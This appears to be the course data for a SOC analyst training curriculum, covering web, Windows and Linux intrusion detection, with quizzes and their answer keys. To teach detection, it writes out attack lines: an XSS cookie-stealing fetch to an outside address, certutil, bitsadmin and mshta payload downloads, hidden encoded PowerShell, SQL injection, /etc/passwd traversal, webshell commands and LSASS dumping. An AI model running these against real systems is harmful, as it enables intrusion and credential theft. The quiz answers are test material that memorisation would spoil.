        L("What exfiltration looks like", "Reading", 10, [
          { p: "Data leaving looks like data arriving, only the direction is wrong for that host. The signals are volume, timing and destination." },
          { ul: ["<strong>Volume</strong>: outbound far exceeds the host's baseline.", "<strong>Timing</strong>: starts suddenly, often outside business hours, and runs steadily.", "<strong>Destination</strong>: first-seen, or a hosting provider rather than a service the business uses.", "<strong>Shape</strong>: many small uploads (chunking) or one large POST."] },
          { p: "In a flow record you can state the volume and the destination. You cannot state what the data was. Say what the evidence supports." }
        ]),
        L("Snort and Suricata rule anatomy", "Reading", 12, [
          { p: "An IDS rule is a header and options: action, protocol, addresses, ports, direction, then the detection content and metadata." },
          { code: "alert tcp $HOME_NET any -> $EXTERNAL_NET 443 (\n  msg:\"SOC Arena - beacon to known C2\";\n  flow:established,to_server;\n  content:\"|00 00 00 00|\"; depth:4;\n  dsize:400<>420;\n  threshold: type limit, track by_src, count 1, seconds 60;\n  classtype:trojan-activity;\n  sid:1000010; rev:1;\n)" },
          { p: "Three parts decide whether it is useful: the <em>flow</em> (direction and state), the <em>content</em> (what makes it specific), and the <em>threshold</em> (how often it may fire). A rule without a threshold on a chatty protocol is an alert generator." },
          { callout: { eyebrow: "The honest limit", p: "A signature only catches what you already described. That is why M18 pairs this with hunting." } }
        ]),
        L("Four PCAPs", "Practice", 30, [
          { p: "Four captures from malware-traffic-analysis.net. For each one: identify the infected host, the C2 channel, and what was taken." },
          { p: "Then write one Snort rule for the pattern you found in the first capture, and prove it would have fired by testing it against the same PCAP." },
          { p: "Keep the artefact: a one-page write-up per PCAP, with the 5-tuple, the beacon interval, and the evidence. That is the shape of a real network triage ticket." }
        ])
      ],
      practical: { slug: "pcap-hunt", title: "Find the infected host", min: 90, xp: 220, brief: "Four PCAPs from malware-traffic-analysis.net. Identify the infected host, the C2 channel and the data taken, then write a Snort rule for the pattern you found.", steps: [{ t: "Start with the protocol hierarchy", s: "What is unusual" }, { t: "Isolate the host", s: "By 5-tuple" }, { t: "Find the beacon", s: "Interval and jitter" }, { t: "Write the Snort rule", s: "Match what you found" }] },
      test: {
        count: 10, pass: 80,
        questions: [
          { cat: "Workflow", q: "What is the first thing to look at in an unfamiliar PCAP?", opts: ["The first packet", "Protocol hierarchy and conversations", "The largest packet", "The HTTP payloads"], a: 1, why: "Summary first, then narrow. Scrolling packets is how hours disappear." },
          { cat: "Filters", q: "What is the difference between a capture filter and a display filter?", opts: ["Nothing", "Capture decides what is recorded, display decides what you see", "Capture is faster", "Display filters change the file"], a: 1, why: "If a packet was not captured, no display filter can find it." },
          { cat: "Filters", q: "Which filter shows every SYN from one host?", opts: ["ip.addr == 10.1.4.19", "ip.src == 10.1.4.19 && tcp.flags.syn == 1", "dns", "http.request"], a: 1, why: "Source plus the SYN flag isolates connection attempts from that host." },
          { cat: "Beacons", q: "Which combination is the strongest beacon signal?", opts: ["Large irregular transfers", "Regular interval, small consistent size, one direction", "Random timing, large size", "Bursts at 9am"], a: 1, why: "Machine timing plus fixed payload size is what a check-in looks like." },
          { cat: "Beacons", q: "Why does malware add jitter to a beacon?", opts: ["To send more data", "To defeat simple interval detection", "To avoid DNS", "To use less bandwidth"], a: 1, why: "Jitter randomises the gap, so you have to look at the distribution, not a single interval." },
          { cat: "DNS", q: "Which pattern suggests DNS tunnelling?", opts: ["Short queries to many domains", "Long high-entropy labels under one domain, repeated", "NXDOMAIN spikes alone", "Large A records"], a: 1, why: "Encoded data in the label, many queries, one domain, consistent size." },
          { cat: "DNS", q: "Why does DNS make a good exfiltration channel?", opts: ["It is fast", "Almost every network allows it outbound", "It is encrypted", "It needs no server"], a: 1, why: "Availability, not speed. Blocking DNS breaks the network, so it is rarely blocked." },
          { cat: "Exfil", q: "What can you defensibly claim from a flow record alone?", opts: ["The file was customer data", "Volume, endpoints and timing", "The attacker's identity", "The malware family"], a: 1, why: "Flows carry metadata. Content claims need a higher level of evidence." },
          { cat: "IDS", q: "Which option makes a Snort rule fire only on established client-to-server traffic?", opts: ["flow:established,to_server", "content:\"x\"", "dsize:1", "sid:1"], a: 0, why: "The flow option constrains direction and state, which is what stops a rule firing on the response." },
          { cat: "IDS", q: "Why does a rule need a threshold?", opts: ["To compile", "Otherwise a chatty protocol turns one behaviour into thousands of alerts", "To match content", "To set the action"], a: 1, why: "Thresholds are what separate a detection from an alert generator." }
        ]
      }
    },

    {
      num: 12, id: "m12", slug: "web-attacks", phase: 3, hours: 10,
      title: "Web attack detection",
      blurb: "nginx, Apache and IIS logs, SQLi, XSS, LFI, scanner noise and webshell patterns.",
      guide: "You generate the logs yourself here, which is why the module lands.",
      lessons: [
        L("Reading nginx, Apache and IIS logs", "Reading", 11, [
          { p: "Every web server writes one line per request, and the line is a sentence: who, what, from where, and how it went. Learn the field order once and it applies everywhere with small variations." },
          { code: "# nginx / Apache combined\n203.0.113.9 - - [01/Jan/2027:10:14:22 +0000] \"GET /login.php?user=admin HTTP/1.1\" 200 512 \"-\" \"sqlmap/1.7\"\n#  client        user      timestamp                        request                            status size referer  user-agent" },
          { p: "Four fields do most of the work in triage: the request path (what they asked for), the status code (did it work), the size (did they get data), and the user-agent (sqlmap, nikto, gobuster, and curl all announce themselves unless told not to)." },
          { callout: { eyebrow: "The one thing to remember", p: "Status 200 with a large size on a path that should not exist is a win for the attacker. Status 404 is a scan looking for something that is not there." } }
        ]),
        L("SQLi and XSS in a log line", "Reading", 12, [
          { p: "Attacks arrive in the request. SQL injection puts quotes, UNION and comment markers into a parameter. Cross-site scripting puts script tags or event handlers into anything reflected back to a browser." },
          { code: "# SQLi, url-encoded\nGET /item.php?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users--\n# XSS\nGET /search?q=<script>fetch('//45.9.148.3/?c='+document.cookie)</script>\n# both look like noise until you decode them" },
          { p: "Read the raw request, then decode it. Most of what looks like gibberish is URL encoding, and the actual payload is obvious once decoded." },
          { p: "A successful SQLi usually shows as a 200 with an unusually large response, or a burst of requests to the same parameter with different payloads: the attacker is probing for the one that works." }
        ]),
        L("LFI, RFI and path traversal", "Reading", 10, [
          { p: "Local file inclusion asks the application to read a file it should not: <code>../../../../etc/passwd</code>. Remote file inclusion goes further and asks it to fetch a file from the attacker's server, which turns into code execution." },
          { p: "In logs, the signal is dot-dot-slash sequences and absolute paths in a parameter, plus a 200 response with a size that suggests a file came back. Encoded traversal (%2e%2e%2f) is the same thing with the filter defeated." },
          { p: "Path traversal on a static server usually returns 400 or 404 because the server normalises it. On a badly written application, it returns the file." }
        ]),
        L("Scanner noise from nikto and gobuster", "Reading", 10, [
          { p: "Before the attack comes the scan. A scanner walks a list of paths and records the status of each: 200 exists, 403 forbidden but present, 404 nothing there. The pattern is many paths, one host, a few seconds." },
          { code: "# what a directory scan looks like in aggregate\nGET /admin 404\nGET /backup 404\nGET /.git 403\nGET /phpmyadmin 404\nGET /server-status 200      <-- found something\n# 200 requests in 40 seconds from one IP" },
          { p: "Scanner noise is mostly not an incident on its own. It becomes one when the scan is followed by requests that use what it found. Correlate by time: scan at 10:14, /server-status requests at 10:22 is a story; a scan alone is background." }
        ]),
        L("Webshell upload and access patterns", "Reading", 11, [
          { p: "A webshell is a small file uploaded through a legitimate feature, which then runs commands. The upload is often a normal POST to a normal endpoint; the access is what gives it away." },
          { ul: ["<strong>Upload</strong>: a POST to an upload endpoint with a filename ending in .php, .jsp, .aspx, or a double extension such as .jpg.php.", "<strong>Access</strong>: repeated GET or POST to that odd path, with parameters that look like commands.", "<strong>Response size</strong>: small and consistent, which is the output of a command.", "<strong>Timing</strong>: regular, because it is being used as a console."] },
          { code: "# the pair that matters\nPOST /upload.php            200   (the drop)\nGET  /uploads/x.php?cmd=whoami   200  412  (the use)" },
          { p: "Search the access log for the path from the upload, not for the word webshell. The file name is whatever the attacker chose." }
        ]),
        L("WAF alerts and web DDoS", "Reading", 9, [
          { p: "A WAF alert is a rule that fired on a request before it reached the application. Useful, and misleading: a WAF blocks a lot and logs a lot, and most of what it logs is scanners." },
          { p: "Read the WAF alert together with the access log. If the WAF blocked it and the application never saw it, the severity is low. If the WAF logged it and the request still returned 200, the WAF did not stop it." },
          { p: "Web DDoS looks different from a data attack: request volume, many sources, one endpoint, and the tell is the response time climbing before the errors start." }
        ]),
        L("What normal looks like", "Reading", 10, [
          { p: "You cannot spot an attack without a baseline. The three baselines worth having: requests per minute per host, the top twenty paths, and the distribution of user agents." },
          { code: "# the three baselines, in SPL\nindex=web | timechart span=5m count by host\nindex=web | top limit=20 path\nindex=web | top limit=10 user_agent" },
          { p: "Once you have them, the anomalies jump: a path that has never been requested, a user agent that is not a browser, a host that triples its request rate at 3am." }
        ]),
        L("Parse a web log end to end", "Practice", 20, [
          { p: "The module ships a web access log from a real-looking intrusion: scanner noise first, then the SQLi attempts, then a webshell uploaded through a legitimate feature and used as a console. Read it, find the window, and write the SPL." },
          { p: "The artefact is a query you could hand to a colleague: one that shows the attack requests and the successful ones in the same result." }
        ])
      ],
      practical: { slug: "web-log-hunt", title: "Find the attack window", min: 80, xp: 200, brief: "Parse the supplied web access log, find the attack window, and build the SPL that surfaces both the attack requests and the webshell hits.", steps: [{ t: "Open the supplied log", s: "Staged access log" }, { t: "Find the window", s: "Scan, then exploitation" }, { t: "Write the SPL", s: "Attack plus shell hits" }, { t: "Explain the verdict", s: "One paragraph" }] },
      test: {
        count: 10, pass: 80,
        questions: [
          { cat: "Logs", q: "Which combination in an access log most suggests a successful attack?", opts: ["404 with a small response", "200 with an unusually large response on an unexpected path", "403 on /admin", "500 on the home page"], a: 1, why: "A success with data returned on a path that should not exist is the shape of a win." },
          { cat: "Logs", q: "A burst of 404s across many paths from one IP is what?", opts: ["An attack that succeeded", "A directory scan looking for something that exists", "A normal crawler", "A DDoS"], a: 1, why: "The 404s are the scan. The 200 among them is what it found." },
          { cat: "SQLi", q: "What does a UNION SELECT in a parameter indicate?", opts: ["A normal query", "An attempt to append a second query and read other tables", "A syntax error", "A backup job"], a: 1, why: "UNION appends attacker-controlled results to the application's own query." },
          { cat: "SQLi", q: "Why decode the request before judging it?", opts: ["It is faster", "The payload is usually URL-encoded and obvious once decoded", "Logs are encrypted", "To find the user agent"], a: 1, why: "%27 and %20 hide the payload until decoded." },
          { cat: "XSS", q: "Which log entry suggests reflected XSS probing?", opts: ["A POST to /login", "A script tag or event handler in a query parameter", "A 404 on /favicon.ico", "A long user-agent"], a: 1, why: "XSS arrives in reflected input: query strings, form fields, headers." },
          { cat: "LFI", q: "What does ../../../../etc/passwd in a parameter attempt?", opts: ["A directory listing", "Local file inclusion through path traversal", "A SQL injection", "A webshell upload"], a: 1, why: "Traversal climbs out of the intended directory to read a file the application can reach." },
          { cat: "Scanners", q: "When does scanner noise become an incident?", opts: ["Immediately", "When later requests use what the scan found", "When it is from a foreign IP", "When it exceeds 100 requests"], a: 1, why: "Correlate by time: scan first, exploitation of the discovered path after." },
          { cat: "Webshell", q: "Which pair is the clearest webshell story?", opts: ["GET / then GET /favicon.ico", "POST /upload.php then repeated GETs to /uploads/x.php with command parameters", "Many 404s", "One 500 error"], a: 1, why: "The drop, then the use. The upload alone could be legitimate; the repeated command access is not." },
          { cat: "WAF", q: "A WAF alert fires and the access log shows 200 for the same request. What does that mean?", opts: ["The WAF blocked it", "The request reached the application and succeeded", "The log is wrong", "The WAF is disabled"], a: 1, why: "WAF logs are not blocks. Check the application's own response before deciding severity." },
          { cat: "Baseline", q: "Which baseline best helps you spot a web attack?", opts: ["Total disk usage", "Top paths and user-agent distribution per host", "CPU temperature", "Number of users"], a: 1, why: "A never-before-seen path or a non-browser user agent stands out only against a baseline." }
        ]
      }
    },

    {
      num: 13, id: "m13", slug: "windows-intrusion", phase: 3, hours: 12,
      title: "Windows intrusion triage",
      blurb: "The hands-on-keyboard chain, end to end, caught in Wazuh and Splunk and written as a timeline.",
      guide: "Eight techniques, eight alerts, one timeline. This is the module your interview will ask about.",
      lessons: [
        L("Initial access and execution", "Reading", 12, [
          { p: "An intrusion on a Windows estate starts one of four ways: a phish that led to a document macro, a vulnerable internet-facing service, stolen credentials used over VPN or RDP, or a supply-chain installer. Each leaves a different first footprint." },
          { ul: ["<strong>Document macro</strong>: winword.exe spawning powershell.exe or cmd.exe, Sysmon 1.", "<strong>Service exploit</strong>: w3wp.exe or a service account spawning a shell.", "<strong>Stolen credentials</strong>: 4624 type 10 or 3 from an unusual source, no malware at all.", "<strong>Installer</strong>: a signed binary that then drops an unsigned one."] },
          { p: "The execution phase is where telemetry is richest. Sysmon event 1 with the command line, event 3 for the network connection that follows, event 11 for the file it dropped. Three events that tell the first chapter of the story." },
          { callout: { eyebrow: "The one thing to remember", p: "Read the parent. A malicious process is interesting; a legitimate process launching a malicious child is the actual finding." } }
        ]),
        L("LOLBins and encoded PowerShell", "Reading", 12, [
          { p: "Living-off-the-land binaries are signed Microsoft tools an attacker uses instead of malware: certutil, bitsadmin, mshta, regsvr32, rundll32, wmic, msbuild. Nothing to install, nothing to detect by hash." },
          { code: "# the four you will actually see\npowershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQ...\ncertutil -urlcache -split -f http://45.9.148.3/a.exe a.exe\nbitsadmin /transfer j /download /priority high http://45.9.148.3/a.exe C:\\a.exe\nmshta http://45.9.148.3/x.hta" },
          { p: "Encoded PowerShell is base64 of UTF-16 text. Decode it before you judge it: <code>-enc</code> alone is not proof, because some installers use it legitimately, but a decoded payload that downloads and executes is unambiguous." },
          { p: "Detection that holds up: unusual parent for a shell, hidden window flags, an encoded command longer than a screen, and a network connection from the same process within seconds." }
        ]),
        L("Persistence: Run keys, services, tasks, WMI", "Reading", 13, [
          { p: "Four places Windows will run something for you later, and each has a specific event." },
          { ul: ["<strong>Run keys</strong>: HKCU or HKLM Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run. Sysmon event 13 (registry value set).", "<strong>Services</strong>: a new service, event 7045, usually pointing at a binary in a writable path.", "<strong>Scheduled tasks</strong>: event 4698, or schtasks.exe on a command line, or Sysmon 1 with task arguments.", "<strong>WMI subscription</strong>: permanent event consumer, which is quiet and survives reboots. Sysmon 19/20/21 or a WMI activity log entry."] },
          { code: "# the check that finds most of it\nindex=main EventCode=7045 | table _time, host, Service_Name, Service_File_Name\nindex=main EventCode=4698 | table _time, host, TaskName, Command" },
          { p: "Look at where the binary lives. A service running from C:\\\\Windows\\\\System32 is normal; the same service running from C:\\\\Users\\\\Public\\\\ or C:\\\\ProgramData\\\\ is a finding." },
          { callout: { eyebrow: "Triage shortcut", p: "New service plus a binary in a user-writable path plus creation outside a patch window is enough to escalate without further analysis." } }
        ]),
        L("Privilege escalation", "Reading", 10, [
          { p: "An attacker with a normal user wants SYSTEM or an administrator. On Windows the signals are: a process running as SYSTEM that should not be, a new member added to the local administrators group, and token manipulation tools." },
          { ul: ["<strong>4720 / 4732</strong>: user created, user added to a group. A new local admin is 4732 with Administrators.", "<strong>4672</strong>: special privileges assigned, which follows an admin logon.", "<strong>UAC bypass</strong>: a medium-integrity process spawning a high-integrity one without a prompt.", "<strong>Unquoted service path or weak permissions</strong>: a service binary replaced by the attacker's own."] },
          { p: "The reliable question: did an account gain a privilege it did not have yesterday? That is a 4732 with a timestamp, and it is a finding you can defend." }
        ]),
        L("Credential access: LSASS and SAM", "Reading", 11, [
          { p: "Credentials are the goal, because they let the attacker move without malware. Two targets: LSASS in memory (live credentials and hashes) and the SAM database (local account hashes)." },
          { code: "# the detections\nSysmon 10: process accessed lsass.exe with read rights\n  (GrantedAccess 0x1010 or 0x1410 are the classics)\n4688: procdump.exe -ma lsass.exe\n4688: reg save HKLM\\\\SAM sam.hiv\nEvent 4656: handle to lsass requested" },
          { p: "Mimikatz is rarely the tool any more; the behaviour is the same. Any process that is not a known security product reading LSASS memory is worth an alert." },
          { callout: { eyebrow: "Why this matters more than malware", p: "Once hashes are stolen, the attacker is a legitimate user with legitimate credentials. Detection has to move to behaviour: unusual logons, unusual hosts, unusual times." } }
        ]),
        L("Lateral movement", "Reading", 12, [
          { p: "Moving from host to host uses the tools the estate already trusts: SMB, WMI, RDP, WinRM, scheduled tasks on a remote machine. Each leaves a logon on the destination and a process on the source." },
          { code: "# the four, and what each leaves on the target\nPsExec      -> 7045 service (PSEXESVC) + 4624 type 3\nWMI         -> 4624 type 3 + WmiPrvSE.exe spawning a shell\nRDP         -> 4624 type 10 + 4778 session reconnect\nSMB         -> 5140 share accessed + 4624 type 3" },
          { p: "The pivot question: which host did this account touch next, and did that host ever talk to it before. Lateral movement is almost always a first-time connection, which is exactly what makes it detectable." },
          { p: "In Splunk, the search that finds it is a distinct-host count per account over a short window. One account touching six workstations in ten minutes is not an admin doing their job, unless it is." }
        ]),
        L("Exfiltration", "Reading", 9, [
          { p: "The last stage, and the one with the least malware. Data goes out over HTTPS, a cloud storage API, or DNS. The signal is volume and destination, not content." },
          { p: "Look for: a workstation uploading more than it downloads, a first-time destination that is a hosting provider, traffic at an hour that host is normally asleep, and compression tools running before it." },
          { p: "In a ticket, state the volume and the destination and say what you cannot see. '412 MB to a first-seen address over 40 minutes' is defensible; 'customer data was stolen' is not, unless you have the content." }
        ]),
        L("Correlating Security with Sysmon", "Reading", 12, [
          { p: "The Security log tells you who authenticated and what account changed. Sysmon tells you what ran, what it touched, and where it connected. Together they are a timeline; separately they are two lists." },
          { code: "# the join that builds a story\nindex=main (EventCode=4624 OR EventCode=1 OR EventCode=3 OR EventCode=11)\n| eval evt=case(EventCode=4624,\"logon\", EventCode=1,\"process\", EventCode=3,\"network\", EventCode=11,\"file\")\n| table _time, host, evt, User, Image, CommandLine, DestinationIp\n| sort _time" },
          { p: "Read it as sentences: at 09:14 a logon; at 09:15 a document opened; at 09:15:06 a shell spawned from the document; at 09:15:09 that shell connected out. Four events, one story, and every one of them is defensible." },
          { callout: { eyebrow: "What makes a good timeline", p: "Every line has a time, a host, an actor and an action. If a line is missing one of those, you cannot use it in a report." } }
        ]),
        L("Eight techniques, one timeline", "Practice", 30, [
          { p: "The module ships recordings of eight techniques, already executed on a Windows host: the Sysmon and Security events for each one. Replay them into Wazuh and Splunk, catch each in the data, then build the timeline and answer 'what happened, in what order'." },
          { ul: ["T1059.001 encoded PowerShell", "T1547.001 Run key", "T1543.003 new service", "T1053.005 scheduled task", "T1003.001 LSASS access", "T1021.002 SMB admin share", "T1055 process injection", "T1071 C2 over HTTPS"] },
          { p: "Work one recording at a time and note which alert came from which behaviour. That discipline is what turns a lab into evidence." }
        ])
      ],
      practical: { slug: "windows-timeline", title: "Eight techniques, one timeline", min: 90, xp: 240, brief: "Replay eight recorded techniques into Wazuh and Splunk, catch every one in the data, build the timeline, then answer what happened, in what order.", steps: [{ t: "Snapshot first", s: "Always" }, { t: "Replay the recordings", s: "One at a time" }, { t: "Catch each one", s: "Wazuh and Splunk" }, { t: "Build the timeline", s: "Then explain it" }] },
      test: {
        count: 10, pass: 80,
        questions: [
          { cat: "Execution", q: "Which parent-child pair is the classic malicious document chain?", opts: ["explorer.exe -> notepad.exe", "winword.exe -> powershell.exe -enc", "svchost.exe -> lsass.exe", "services.exe -> spoolsv.exe"], a: 1, why: "A document process launching an encoded shell is the signature of macro-based initial access." },
          { cat: "LOLBins", q: "What makes a LOLBin hard to detect?", opts: ["It is encrypted", "It is a signed Microsoft binary used for its legitimate function", "It only runs at night", "It leaves no logs"], a: 1, why: "Nothing to hash and nothing to block. Detection has to look at the parent, arguments and context." },
          { cat: "PowerShell", q: "-enc in a PowerShell command means what?", opts: ["The command is encrypted", "The command is base64 of UTF-16 text and should be decoded", "It is signed", "It runs elevated"], a: 1, why: "It is encoding, not encryption. Decode it before judging; the payload is readable." },
          { cat: "Persistence", q: "Which event records a new service being installed?", opts: ["4624", "4698", "7045", "1102"], a: 2, why: "7045. A service binary in a user-writable path is the escalation trigger." },
          { cat: "Persistence", q: "Which persistence mechanism survives reboots and is the quietest to spot?", opts: ["Run key", "Scheduled task", "WMI event subscription", "New service"], a: 2, why: "WMI subscriptions leave little in the usual places and need Sysmon 19/20/21 or the WMI log." },
          { cat: "Escalation", q: "Which event shows an account added to the local administrators group?", opts: ["4720", "4732", "4672", "4688"], a: 1, why: "4732 is member added to a security-enabled local group. 4720 is user created." },
          { cat: "Credentials", q: "Sysmon event 10 on lsass.exe from an unknown process suggests what?", opts: ["A backup", "Credential dumping", "A Windows update", "A driver install"], a: 1, why: "Process access to LSASS with read rights is how credentials and hashes are extracted." },
          { cat: "Lateral", q: "PsExec leaves which artefact on the target?", opts: ["A scheduled task", "A service named PSEXESVC and a type 3 logon", "A WMI subscription", "An RDP session"], a: 1, why: "PsExec installs a temporary service to run its payload, which shows as 7045 plus a network logon." },
          { cat: "Lateral", q: "Which pattern best indicates lateral movement?", opts: ["One account touching many hosts it has never touched, quickly", "Many accounts on one host", "One host with high CPU", "Many failed logons on one account"], a: 0, why: "First-time connections across hosts in a short window is the shape of a pivot." },
          { cat: "Timeline", q: "What must every timeline line contain?", opts: ["A hash", "Time, host, actor, action", "A ticket number", "The malware family"], a: 1, why: "Without all four you cannot defend the line in a report." }
        ]
      }
    },

    {
      num: 14, id: "m14", slug: "linux-intrusion", phase: 3, hours: 10,
      title: "Linux intrusion triage",
      blurb: "Brute force to persistence, reconstructed from staged Linux logs and detected across three sources.",
      guide: "You reconstruct a log bundle blind first, then check it against the full dataset. That order matters.",
      lessons: [
        L("SSH brute force vs a successful login", "Reading", 11, [
          { p: "The same three lines from M3, now as an investigation. Failures, then a success, then what the session did. The verdict depends on whether the success was a real user at a real time." },
          { code: "sshd: Failed password for invalid user admin from 45.9.148.3\nsshd: Failed password for root from 45.9.148.3\nsshd: Accepted password for deploy from 45.9.148.3\nsudo: deploy : TTY=pts/1 ; COMMAND=/bin/bash" },
          { p: "Check three things: was the successful account a service account that should never log in interactively, did the source address appear in any previous auth log, and how long between the success and the first command. Seconds means the password was known, not guessed." }
        ]),
        L("sudo abuse", "Reading", 10, [
          { p: "sudo is where Linux privilege escalation shows up. A normal user running a shell as root, a new entry in sudoers, or a command that should never need root." },
          { code: "# the three lines that matter\nsudo: alice : TTY=pts/0 ; COMMAND=/bin/bash\nsudo: alice : TTY=pts/0 ; COMMAND=/usr/bin/visudo\n# and the file change\naudit: /etc/sudoers modified by uid=1000" },
          { p: "A sudoers edit is a persistence mechanism as well as an escalation: it grants access again after a password reset. Treat it as both." }
        ]),
        L("Persistence: cron, systemd, bashrc, keys", "Reading", 12, [
          { p: "Four places, four fingerprints. The one that survives a password reset is the SSH key, which is why it is always checked." },
          { ul: ["<strong>cron</strong>: a line in /etc/cron.d, /var/spool/cron/crontabs or a user crontab. Look for curl piping to bash and every-minute intervals.", "<strong>systemd</strong>: a unit in /etc/systemd/system enabled at boot, created recently, with no package behind it.", "<strong>.bashrc / profile.d</strong>: a line that runs on every login.", "<strong>authorized_keys</strong>: a new public key in ~/.ssh, which is password-less and permanent."] },
          { code: "find /etc/cron.d /var/spool/cron -newermt '-7 days' -ls\nsystemctl list-unit-files --state=enabled | grep -v '@'\nfind /home /root -name authorized_keys -newermt '-7 days' -exec cat {} \\;\ngrep -rn 'curl\\|wget\\|base64' /etc/profile.d ~/.bashrc /etc/bash.bashrc 2>/dev/null" }
        ]),
        L("Reverse shells", "Reading", 11, [
          { p: "A reverse shell makes the victim connect out to the attacker, which defeats inbound firewalls. The signature is a process making an outbound connection to a high port on an unfamiliar address." },
          { code: "# what the logs show, not what the payload says\n# the process tree: a web user spawning a shell\nwww-data 1234  1  /bin/bash -i        parent: nginx\n# and the connection it opened\nCONNECT 45.9.148.3:4444  pid=1234  bytes_out=1820\n# auditd, if you have execve auditing on\ntype=EXECVE argc=3 a0=\"bash\" a1=\"-i\"" },
          { p: "Detect on the parent. A web server user spawning a shell is the alert; the connection itself may be encrypted or short-lived." }
        ]),
        L("Web shells on Linux", "Reading", 10, [
          { p: "A PHP or JSP file dropped in a web directory that runs commands. The file is the persistence, the web server is the execution path, and the access log holds both." },
          { code: "POST /uploads/avatar.php  200   (uploaded through a legitimate feature)\nGET /uploads/avatar.php?cmd=id  200  58   (used as a console)" },
          { p: "On the host, look for recently modified files in the web root, and for the web user owning files it did not create." }
        ]),
        L("Crypto-mining and log tampering", "Reading", 10, [
          { p: "Two behaviours worth recognising. Mining shows as sustained CPU, an outbound connection to a mining pool, and a process name that imitates a system daemon." },
          { p: "Log tampering is the more serious one: truncated auth.log, a stopped rsyslog, auditd disabled, history cleared. Any of those on a host you are investigating turns a suspicion into a finding." },
          { code: "systemctl status rsyslog auditd | grep -i active\nls -l /var/log/auth.log*        # a suspiciously small file\nauditctl -s | grep enabled     # 0 means auditing is off" }
        ]),
        L("Container basics", "Reading", 9, [
          { p: "Containers add a layer: the host kernel is shared, so a container escape is a host compromise. For triage, three questions: was the container privileged, was it running as root, and did it mount the host filesystem." },
          { p: "The logs you want are the runtime's (docker or containerd), the application's inside the container, and the host's audit log for container start and exec events." }
        ]),
        L("Two passes on the same intrusion", "Practice", 25, [
          { p: "Reconstruct the supplied log bundle blind first, with only the logs and no context, then check it against the full dataset that includes the alerts your rules produced." },
          { p: "Blind first matters: it is what a real ticket looks like. The second pass is what shows you which of your rules fired, and which of them should have." }
        ])
      ],
      practical: { slug: "linux-live", title: "Blind first, then the full dataset", min: 80, xp: 200, brief: "A log bundle to reconstruct blind, then the same intrusion checked against the full dataset and detected in Wazuh, auth.log and auditd.", steps: [{ t: "Reconstruct blind", s: "Log bundle only" }, { t: "Compare with the answer", s: "What you missed" }, { t: "Detect in three sources", s: "Wazuh, auth, auditd" }, { t: "Write the detections", s: "Rules that fire" }] },
      test: {
        count: 10, pass: 80,
        questions: [
          { cat: "SSH", q: "Failed logins followed by a success from the same IP, then sudo within seconds. What does it mean?", opts: ["A user who forgot their password", "A password that was known, not guessed", "A scanner", "A failed attack"], a: 1, why: "Seconds between success and escalation means the credential was already in hand." },
          { cat: "SSH", q: "Which account logging in interactively is most suspicious?", opts: ["A developer at 10am", "A service account that should never have a shell", "An admin during a change window", "root on the console"], a: 1, why: "Service accounts should not log in. Their credentials are often shared and rarely rotated." },
          { cat: "sudo", q: "Why is a sudoers change both escalation and persistence?", opts: ["It is neither", "It grants root and survives a password reset", "It logs twice", "It only works once"], a: 1, why: "The rule stays in the file, so access returns even after the account's password changes." },
          { cat: "Persistence", q: "Which mechanism survives a password reset?", opts: ["A cron job running as the user", "A public key in authorized_keys", "A systemd unit", "A bashrc line"], a: 1, why: "Keys are independent of passwords. A reset does not remove them." },
          { cat: "Persistence", q: "Where would you look for a systemd-based persistence hook?", opts: ["/var/log", "/etc/systemd/system for recently created, enabled units", "/home", "/etc/hosts"], a: 1, why: "Enabled units in /etc/systemd/system with no package behind them are the tell." },
          { cat: "Shells", q: "What is the signature of a reverse shell?", opts: ["Inbound connection on port 22", "A process making an outbound connection to an unfamiliar high port", "A new user account", "A file in /tmp"], a: 1, why: "The victim connects out, which is why inbound firewalls do not stop it." },
          { cat: "Shells", q: "Which parent process for a shell is the clearest red flag?", opts: ["bash spawning bash", "a web server user spawning bash", "cron spawning a script", "systemd spawning a service"], a: 1, why: "www-data or nginx spawning a shell means a web application is executing commands." },
          { cat: "Web shells", q: "What is the strongest signal of a Linux web shell?", opts: ["A large access log", "An upload followed by repeated command-like GETs to the same file", "A 404 spike", "A slow response time"], a: 1, why: "The drop, then the console. The upload alone can be legitimate." },
          { cat: "Tampering", q: "auth.log is suspiciously small and auditd reports enabled=0. What does that suggest?", opts: ["A log rotation", "Deliberate log tampering", "A disk failure", "A normal reboot"], a: 1, why: "Truncated logs plus disabled auditing is not housekeeping. It is a finding." },
          { cat: "Containers", q: "Which container setting most raises the impact of an escape?", opts: ["A read-only filesystem", "Running privileged with the host filesystem mounted", "A non-root user", "A resource limit"], a: 1, why: "Privileged plus host mounts turns a container escape into full host compromise." }
        ]
      }
    },

    {
      num: 15, id: "m15", slug: "malware-analysis", phase: 3, hours: 8,
      title: "Malware and sandbox analysis for the SOC",
      blurb: "No reverse engineering. Read a sandbox report, extract indicators, decide containment.",
      guide: "Three reports, three verdicts. No live malware on your machine, ever.",
      lessons: [
        L("What an L1 needs, and does not", "Reading", 10, [
          { p: "You are not reverse engineering. You need to answer four questions: what did it do, what did it touch, where did it talk to, and does this host need isolating now." },
          { p: "Everything else, the family name, the actor, the campaign, is someone else's job and mostly guesswork at L1. Saying 'I do not know the family, here is what it did' is a professional answer." },
          { callout: { eyebrow: "The one thing to remember", p: "Behaviour beats naming. A report that says what the sample did is worth more than one that names it wrongly." } }
        ]),
        L("Hashes and what they prove", "Reading", 9, [
          { p: "A hash proves identity, not intent. The same MD5 means the same bytes; it says nothing about whether those bytes are malicious. A hash match against a known-bad list is evidence; a hash with no match is not evidence of safety." },
          { code: "# the three you will see\nMD5     fast, broken for security, still used for lookups\nSHA-1   legacy, avoid for new work\nSHA-256 the default: use this in tickets and reports" },
          { p: "Attackers change one byte and the hash changes. That is why hash blocklists age badly and why the behaviour in the report matters more." }
        ]),
        L("Static vs dynamic analysis", "Reading", 10, [
          { p: "Static looks at the file without running it: strings, imports, sections, signatures. Dynamic runs it in a sandbox and records what happens. For L1 work, dynamic is what you read, because it produces the behaviour." },
          { ul: ["<strong>Static gives</strong>: embedded URLs, suspicious imports, packer signatures, embedded documents.", "<strong>Dynamic gives</strong>: process tree, files dropped, registry keys written, network connections, ATT&CK mapping."] },
          { p: "The limitation of dynamic: the sample knows it is in a sandbox and behaves differently. A report that shows nothing is not proof of innocence." }
        ]),
        L("Reading a sandbox report", "Reading", 13, [
          { p: "Five parts of a report matter, and the rest is noise. Read them in this order." },
